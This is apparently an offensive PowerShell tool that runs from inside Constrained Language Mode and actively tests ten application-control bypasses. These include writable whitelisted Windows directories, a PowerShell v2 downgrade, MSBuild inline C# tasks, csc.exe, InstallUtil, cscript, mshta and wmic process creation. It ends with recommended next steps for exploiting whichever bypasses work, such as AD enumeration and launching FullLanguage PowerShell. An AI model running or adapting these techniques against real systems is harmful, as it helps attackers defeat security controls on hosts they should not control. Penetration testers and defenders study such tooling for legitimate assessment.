# CLM BYPASS ACTIVE TESTER
# Actively tests each bypass to see which ones ACTUALLY WORK
# Designed to run FROM within CLM
# Output: screen + C:\Users\Public\clm-bypass-out.txt

$outfile = "C:\Users\Public\clm-bypass-out.txt"
$o = ""
function w($s) { $global:o += $s + "`r`n"; Write-Host $s }

w "============================================"
w " CLM BYPASS ACTIVE TESTER - $(Get-Date)"
w " Host: $env:COMPUTERNAME | User: $env:USERNAME"
w " Current Mode: $($ExecutionContext.SessionState.LanguageMode)"
w "============================================"
w ""

$bypasses = @()

# ===========================================
# TEST 1 - WHITELISTED DIRECTORY BYPASS
# ===========================================
w "[*] TEST 1 - WHITELISTED DIRECTORY BYPASS"
w ("-" * 60)
w "Copying a test script to writable C:\Windows paths and checking language mode..."
w ""

$testScript = '$ExecutionContext.SessionState.LanguageMode'

$whiteDirs = @(
    "C:\Windows\Temp",
    "C:\Windows\Tasks",
    "C:\Windows\tracing",
    "C:\Windows\Registration\CRMLog",
    "C:\Windows\System32\com\dmp",
    "C:\Windows\System32\FxsTmp",
    "C:\Windows\System32\Microsoft\Crypto\RSA\MachineKeys",
    "C:\Windows\System32\spool\drivers\color",
    "C:\Windows\System32\spool\PRINTERS",
    "C:\Windows\System32\spool\SERVERS",
    "C:\Windows\SysWOW64\FxsTmp",
    "C:\Windows\SysWOW64\com\dmp",
    "C:\Windows\SysWOW64\Tasks"
)

foreach ($dir in $whiteDirs) {
    if (-not (Test-Path $dir)) { continue }

    $scriptPath = Join-Path $dir "clm_bypass_test_$(Get-Random).ps1"
    try {
        # Write a test script that outputs language mode
        $testScript | Out-File $scriptPath -Encoding ASCII -ErrorAction Stop

        # Execute it and capture the result
        $result = powershell.exe -ep bypass -nop -file $scriptPath 2>&1 | Out-String
        $result = $result.Trim()

        # Clean up
        Remove-Item $scriptPath -Force -ErrorAction SilentlyContinue

        if ($result -match "FullLanguage") {
            w "[PASS] $dir -> FullLanguage!"
            $bypasses += "Whitelisted Directory: $dir"
        } elseif ($result -match "ConstrainedLanguage") {
            w "[FAIL] $dir -> Still ConstrainedLanguage"
        } else {
            w "[????] $dir -> $result"
        }
    } catch {
        w "[FAIL] $dir -> $($_.Exception.Message)"
        Remove-Item $scriptPath -Force -ErrorAction SilentlyContinue
    }
}
w ""

# ===========================================
# TEST 2 - POWERSHELL v2 DOWNGRADE
# ===========================================
w "[*] TEST 2 - POWERSHELL v2 DOWNGRADE"
w ("-" * 60)

$dotnet2 = Test-Path "C:\Windows\Microsoft.NET\Framework64\v2.0.50727"
$dotnet35 = Test-Path "C:\Windows\Microsoft.NET\Framework64\v3.5"

if ($dotnet2 -or $dotnet35) {
    w "[+] .NET 2.0/3.5 present - testing PSv2..."
    try {
        $ps2Result = powershell.exe -version 2 -nop -command '$ExecutionContext.SessionState.LanguageMode' 2>&1 | Out-String
        $ps2Result = $ps2Result.Trim()
        if ($ps2Result -match "FullLanguage") {
            w "[PASS] PSv2 returns FullLanguage!"
            w "[+] BYPASS: powershell.exe -version 2 -command `"your code`""
            $bypasses += "PowerShell v2 Downgrade"
        } else {
            w "[FAIL] PSv2 result: $ps2Result"
        }
    } catch {
        w "[FAIL] PSv2 test error: $($_.Exception.Message)"
    }
} else {
    w "[FAIL] .NET 2.0/3.5 not installed"
}
w ""

# ===========================================
# TEST 3 - POWERSHELL ISE
# ===========================================
w "[*] TEST 3 - POWERSHELL ISE LANGUAGE MODE"
w ("-" * 60)

if (Test-Path "C:\Windows\System32\WindowsPowerShell\v1.0\powershell_ise.exe") {
    w "[+] ISE is available - testing..."
    try {
        # ISE can't easily be tested headless, but check if it runs differently
        $iseResult = powershell_ise.exe -command '$ExecutionContext.SessionState.LanguageMode' 2>&1 | Out-String
        $iseResult = $iseResult.Trim()
        if ($iseResult -match "FullLanguage") {
            w "[PASS] ISE runs in FullLanguage!"
            $bypasses += "PowerShell ISE"
        } else {
            w "[INFO] ISE test inconclusive - try opening ISE manually and running:"
            w '       $ExecutionContext.SessionState.LanguageMode'
        }
    } catch {
        w "[INFO] ISE can't be tested headless - open it manually and check"
    }
} else {
    w "[FAIL] ISE not found"
}
w ""

# ===========================================
# TEST 4 - MSBUILD C# EXECUTION
# ===========================================
w "[*] TEST 4 - MSBUILD INLINE C# TASK"
w ("-" * 60)

$msbuildPath = "C:\Windows\Microsoft.NET\Framework64\v4.0.30319\MSBuild.exe"
if (-not (Test-Path $msbuildPath)) {
    $msbuildPath = "C:\Windows\Microsoft.NET\Framework\v4.0.30319\MSBuild.exe"
}

if (Test-Path $msbuildPath) {
    w "[+] MSBuild found: $msbuildPath"
    w "[*] Building test project..."

    $msbuildXml = @'
<Project ToolsVersion="4.0" xmlns="http://schemas.microsoft.com/developer/msbuild/2003">
  <Target Name="CLMBypass">
    <CLMTest />
  </Target>
  <UsingTask TaskName="CLMTest" TaskFactory="CodeTaskFactory"
    AssemblyFile="C:\Windows\Microsoft.NET\Framework64\v4.0.30319\Microsoft.Build.Tasks.v4.0.dll">
    <Task>
      <Code Type="Fragment" Language="cs">
        <![CDATA[
          System.Console.WriteLine("MSBUILD_CLM_BYPASS_SUCCESS");
          System.Console.WriteLine("Running as: " + System.Security.Principal.WindowsIdentity.GetCurrent().Name);
          System.Console.WriteLine("PID: " + System.Diagnostics.Process.GetCurrentProcess().Id);
        ]]>
      </Code>
    </Task>
  </UsingTask>
</Project>
'@

    $msbuildFile = "C:\Users\Public\clm_test_msbuild.csproj"
    $msbuildXml | Out-File $msbuildFile -Encoding ASCII

    try {
        $msbResult = cmd /c "$msbuildPath $msbuildFile /nologo 2>&1" | Out-String
        Remove-Item $msbuildFile -Force -ErrorAction SilentlyContinue

        if ($msbResult -match "MSBUILD_CLM_BYPASS_SUCCESS") {
            w "[PASS] MSBUILD EXECUTES C# OUTSIDE CLM!"
            w "[+] Output:"
            $msbResult -split "`n" | Where-Object { $_ -match "MSBUILD_|Running as:|PID:" } | ForEach-Object { w "    $($_.Trim())" }
            $bypasses += "MSBuild Inline C# Task"
        } else {
            w "[FAIL] MSBuild execution blocked or failed"
            w "    Output: $($msbResult.Substring(0, [Math]::Min(500, $msbResult.Length)))"
        }
    } catch {
        w "[FAIL] MSBuild error: $($_.Exception.Message)"
        Remove-Item $msbuildFile -Force -ErrorAction SilentlyContinue
    }
} else {
    w "[FAIL] MSBuild not found"
}
w ""

# ===========================================
# TEST 5 - CSC.EXE COMPILE + RUN
# ===========================================
w "[*] TEST 5 - CSC.EXE (C# COMPILER)"
w ("-" * 60)

$cscPath = "C:\Windows\Microsoft.NET\Framework64\v4.0.30319\csc.exe"
if (-not (Test-Path $cscPath)) {
    $cscPath = "C:\Windows\Microsoft.NET\Framework\v4.0.30319\csc.exe"
}

if (Test-Path $cscPath) {
    w "[+] csc.exe found: $cscPath"
    w "[*] Compiling test program..."

    $csCode = @'
using System;
using System.Security.Principal;
class CLMBypassTest {
    static void Main() {
        Console.WriteLine("CSC_CLM_BYPASS_SUCCESS");
        Console.WriteLine("Running as: " + WindowsIdentity.GetCurrent().Name);
        Console.WriteLine("PID: " + System.Diagnostics.Process.GetCurrentProcess().Id);
        Console.WriteLine("Is Admin: " + new WindowsPrincipal(WindowsIdentity.GetCurrent()).IsInRole(WindowsBuiltInRole.Administrator));
    }
}
'@

    $csFile = "C:\Users\Public\clm_test.cs"
    $exeFile = "C:\Users\Public\clm_test.exe"
    $csCode | Out-File $csFile -Encoding ASCII

    try {
        $cscResult = cmd /c "$cscPath /nologo /out:$exeFile $csFile 2>&1" | Out-String

        if (Test-Path $exeFile) {
            $exeResult = cmd /c "$exeFile 2>&1" | Out-String

            if ($exeResult -match "CSC_CLM_BYPASS_SUCCESS") {
                w "[PASS] CSC.EXE COMPILES AND RUNS C# OUTSIDE CLM!"
                w "[+] Output:"
                $exeResult -split "`n" | Where-Object { $_.Trim() } | ForEach-Object { w "    $($_.Trim())" }
                $bypasses += "csc.exe C# Compiler"
            } else {
                w "[FAIL] Compiled exe blocked from running"
                w "    Output: $exeResult"
            }
        } else {
            w "[FAIL] Compilation failed:"
            w "    $cscResult"
        }
    } catch {
        w "[FAIL] csc.exe error: $($_.Exception.Message)"
    }

    # Cleanup
    Remove-Item $csFile -Force -ErrorAction SilentlyContinue
    Remove-Item $exeFile -Force -ErrorAction SilentlyContinue
} else {
    w "[FAIL] csc.exe not found"
}
w ""

# ===========================================
# TEST 6 - INSTALLUTIL
# ===========================================
w "[*] TEST 6 - INSTALLUTIL (.NET ASSEMBLY LOADER)"
w ("-" * 60)

$installUtilPath = "C:\Windows\Microsoft.NET\Framework64\v4.0.30319\InstallUtil.exe"
if (-not (Test-Path $installUtilPath)) {
    $installUtilPath = "C:\Windows\Microsoft.NET\Framework\v4.0.30319\InstallUtil.exe"
}

if (Test-Path $installUtilPath) {
    w "[+] InstallUtil found: $installUtilPath"

    # Need csc to compile a test assembly
    if (Test-Path $cscPath) {
        $iuCode = @'
using System;
using System.ComponentModel;
using System.Configuration.Install;
using System.Security.Principal;

[RunInstaller(true)]
public class CLMBypassInstaller : Installer {
    public override void Uninstall(System.Collections.IDictionary savedState) {
        Console.WriteLine("INSTALLUTIL_CLM_BYPASS_SUCCESS");
        Console.WriteLine("Running as: " + WindowsIdentity.GetCurrent().Name);
    }
}
'@

        $iuCs = "C:\Users\Public\clm_iu_test.cs"
        $iuDll = "C:\Users\Public\clm_iu_test.dll"
        $iuCode | Out-File $iuCs -Encoding ASCII

        try {
            $null = cmd /c "$cscPath /nologo /target:library /out:$iuDll $iuCs /r:System.Configuration.Install.dll 2>&1"

            if (Test-Path $iuDll) {
                $iuResult = cmd /c "$installUtilPath /LogFile= /LogToConsole=false /U $iuDll 2>&1" | Out-String

                if ($iuResult -match "INSTALLUTIL_CLM_BYPASS_SUCCESS") {
                    w "[PASS] INSTALLUTIL EXECUTES .NET OUTSIDE CLM!"
                    $iuResult -split "`n" | Where-Object { $_ -match "INSTALLUTIL_|Running as:" } | ForEach-Object { w "    $($_.Trim())" }
                    $bypasses += "InstallUtil .NET Assembly"
                } else {
                    w "[FAIL] InstallUtil blocked or failed"
                }
            } else {
                w "[FAIL] Could not compile test DLL"
            }
        } catch {
            w "[FAIL] InstallUtil error: $($_.Exception.Message)"
        }

        Remove-Item $iuCs -Force -ErrorAction SilentlyContinue
        Remove-Item $iuDll -Force -ErrorAction SilentlyContinue
    } else {
        w "[INFO] Need csc.exe to test InstallUtil (not found)"
    }
} else {
    w "[FAIL] InstallUtil not found"
}
w ""

# ===========================================
# TEST 7 - CSCRIPT / WSCRIPT (VBScript)
# ===========================================
w "[*] TEST 7 - CSCRIPT (VBScript EXECUTION)"
w ("-" * 60)

if (Test-Path "C:\Windows\System32\cscript.exe") {
    $vbsCode = 'WScript.Echo "CSCRIPT_CLM_BYPASS_SUCCESS"'
    $vbsFile = "C:\Users\Public\clm_test.vbs"
    $vbsCode | Out-File $vbsFile -Encoding ASCII

    try {
        $vbsResult = cscript //nologo $vbsFile 2>&1 | Out-String
        Remove-Item $vbsFile -Force -ErrorAction SilentlyContinue

        if ($vbsResult -match "CSCRIPT_CLM_BYPASS_SUCCESS") {
            w "[PASS] CSCRIPT EXECUTES VBScript OUTSIDE CLM!"
            $bypasses += "CScript VBScript"
        } else {
            w "[FAIL] CScript blocked: $vbsResult"
        }
    } catch {
        w "[FAIL] CScript error: $($_.Exception.Message)"
        Remove-Item $vbsFile -Force -ErrorAction SilentlyContinue
    }
} else {
    w "[FAIL] cscript.exe not found"
}
w ""

# ===========================================
# TEST 8 - MSHTA (HTA Execution)
# ===========================================
w "[*] TEST 8 - MSHTA (HTA EXECUTION)"
w ("-" * 60)

if (Test-Path "C:\Windows\System32\mshta.exe") {
    w "[+] mshta.exe is available"
    try {
        $mshtaResult = cmd /c 'mshta vbscript:Execute("CreateObject(""Wscript.Shell"").Run ""cmd /c echo MSHTA_CLM_BYPASS_SUCCESS > C:\Users\Public\mshta_test.txt"", 0:close") 2>&1'

        Start-Sleep -Seconds 2

        if (Test-Path "C:\Users\Public\mshta_test.txt") {
            $mshtaContent = Get-Content "C:\Users\Public\mshta_test.txt" -Raw
            Remove-Item "C:\Users\Public\mshta_test.txt" -Force -ErrorAction SilentlyContinue

            if ($mshtaContent -match "MSHTA_CLM_BYPASS_SUCCESS") {
                w "[PASS] MSHTA EXECUTES CODE OUTSIDE CLM!"
                $bypasses += "MSHTA HTA Execution"
            } else {
                w "[FAIL] MSHTA ran but output unexpected"
            }
        } else {
            w "[FAIL] MSHTA blocked or did not produce output"
        }
    } catch {
        w "[FAIL] MSHTA error: $($_.Exception.Message)"
    }
} else {
    w "[FAIL] mshta.exe not found"
}
w ""

# ===========================================
# TEST 9 - WMIC PROCESS CREATE
# ===========================================
w "[*] TEST 9 - WMIC PROCESS CREATION"
w ("-" * 60)

if (Test-Path "C:\Windows\System32\wbem\wmic.exe") {
    try {
        $wmicResult = wmic process call create "cmd /c echo WMIC_CLM_BYPASS_SUCCESS > C:\Users\Public\wmic_test.txt" 2>&1 | Out-String

        Start-Sleep -Seconds 2

        if (Test-Path "C:\Users\Public\wmic_test.txt") {
            $wmicContent = Get-Content "C:\Users\Public\wmic_test.txt" -Raw
            Remove-Item "C:\Users\Public\wmic_test.txt" -Force -ErrorAction SilentlyContinue

            if ($wmicContent -match "WMIC_CLM_BYPASS_SUCCESS") {
                w "[PASS] WMIC PROCESS CREATE WORKS!"
                $bypasses += "WMIC Process Create"
            }
        } else {
            w "[FAIL] WMIC process create blocked"
        }
    } catch {
        w "[FAIL] WMIC error: $($_.Exception.Message)"
    }
} else {
    w "[FAIL] wmic.exe not found"
}
w ""

# ===========================================
# TEST 10 - MSBUILD FULLANGUAGE PS LAUNCHER
# ===========================================
w "[*] TEST 10 - MSBUILD -> FULLLANGUAGE POWERSHELL"
w ("-" * 60)
w "If MSBuild works, testing if it can launch PowerShell in FullLanguage..."

if ($bypasses -match "MSBuild") {
    $launcherXml = @'
<Project ToolsVersion="4.0" xmlns="http://schemas.microsoft.com/developer/msbuild/2003">
  <Target Name="FullLangPS">
    <FullLangTask />
  </Target>
  <UsingTask TaskName="FullLangTask" TaskFactory="CodeTaskFactory"
    AssemblyFile="C:\Windows\Microsoft.NET\Framework64\v4.0.30319\Microsoft.Build.Tasks.v4.0.dll">
    <Task>
      <Reference Include="System.Management.Automation" />
      <Code Type="Fragment" Language="cs">
        <![CDATA[
          using (var ps = System.Management.Automation.PowerShell.Create()) {
              ps.AddScript("$ExecutionContext.SessionState.LanguageMode");
              var results = ps.Invoke();
              foreach (var r in results) {
                  System.Console.WriteLine("PS_LANGUAGE_MODE: " + r.ToString());
              }
          }
        ]]>
      </Code>
    </Task>
  </UsingTask>
</Project>
'@

    $launcherFile = "C:\Users\Public\clm_ps_launcher.csproj"
    $launcherXml | Out-File $launcherFile -Encoding ASCII

    try {
        $launchResult = cmd /c "$msbuildPath $launcherFile /nologo 2>&1" | Out-String
        Remove-Item $launcherFile -Force -ErrorAction SilentlyContinue

        if ($launchResult -match "PS_LANGUAGE_MODE:\s*FullLanguage") {
            w "[PASS] MSBUILD LAUNCHES POWERSHELL IN FULLLANGUAGE!"
            w "[+] This is the full CLM escape!"
            $bypasses += "MSBuild -> FullLanguage PowerShell"
        } elseif ($launchResult -match "PS_LANGUAGE_MODE") {
            $mode = ($launchResult | Select-String "PS_LANGUAGE_MODE").ToString().Trim()
            w "[INFO] MSBuild PS runspace mode: $mode"
        } else {
            w "[FAIL] Could not launch PS from MSBuild (may need different assembly path)"
        }
    } catch {
        w "[FAIL] MSBuild PS launcher error: $($_.Exception.Message)"
        Remove-Item $launcherFile -Force -ErrorAction SilentlyContinue
    }
} else {
    w "[SKIP] MSBuild not available - skipping this test"
}
w ""

# ===========================================
# FINAL SUMMARY
# ===========================================
w ""
w "============================================"
w " CLM BYPASS RESULTS"
w "============================================"
w ""

if ($bypasses.Count -gt 0) {
    w "[+] WORKING BYPASSES FOUND: $($bypasses.Count)"
    w ""
    $priority = 1
    foreach ($bp in $bypasses) {
        w "  $priority. $bp"
        $priority++
    }
    w ""
    w " RECOMMENDED NEXT STEPS:"
    w ""

    if ($bypasses -match "Whitelisted Directory") {
        $winDir = ($bypasses | Where-Object { $_ -match "Whitelisted Directory" } | Select-Object -First 1) -replace "Whitelisted Directory: ", ""
        w " [EASIEST] Copy scripts to whitelisted dir and run:"
        w "   Copy-Item `"script.ps1`" `"$winDir\script.ps1`""
        w "   powershell -ep bypass -file `"$winDir\script.ps1`""
        w ""
    }

    if ($bypasses -match "MSBuild.*FullLanguage") {
        w " [BEST] MSBuild launches FullLanguage PowerShell!"
        w "   Any C# code inside MSBuild can create a PS runspace"
        w "   with no CLM restrictions. Full ADSI/.NET access."
        w ""
    } elseif ($bypasses -match "MSBuild") {
        w " [GOOD] MSBuild runs C# outside CLM"
        w "   Write AD enum logic in C# inside MSBuild XML"
        w "   Or use MSBuild to compile + run a custom .exe"
        w ""
    }

    if ($bypasses -match "csc.exe") {
        w " [GOOD] csc.exe can compile custom tools"
        w "   Write C# source -> compile -> run as .exe"
        w "   No CLM restrictions on compiled executables"
        w ""
    }

    if ($bypasses -match "CScript") {
        w " [ALT] CScript for VBScript execution"
        w "   ADSI queries work in VBScript (GetObject, LDAP://)"
        w ""
    }
} else {
    w "[!] NO BYPASSES FOUND"
    w "[!] CLM + AppLocker + ThreatLocker is holding strong"
    w ""
    w " FALLBACK OPTIONS:"
    w "  - cmd.exe + native commands (always works)"
    w "  - dsquery/dsget for AD enumeration"
    w "  - certutil/certreq for cert operations"
    w "  - net/nltest for domain info"
    w "  - reg for registry operations"
}

w ""
w "============================================"
w " DONE - $(Get-Date)"
w "============================================"

$o | Out-File -FilePath $outfile -Encoding UTF8
Write-Host "[+] Saved to $outfile"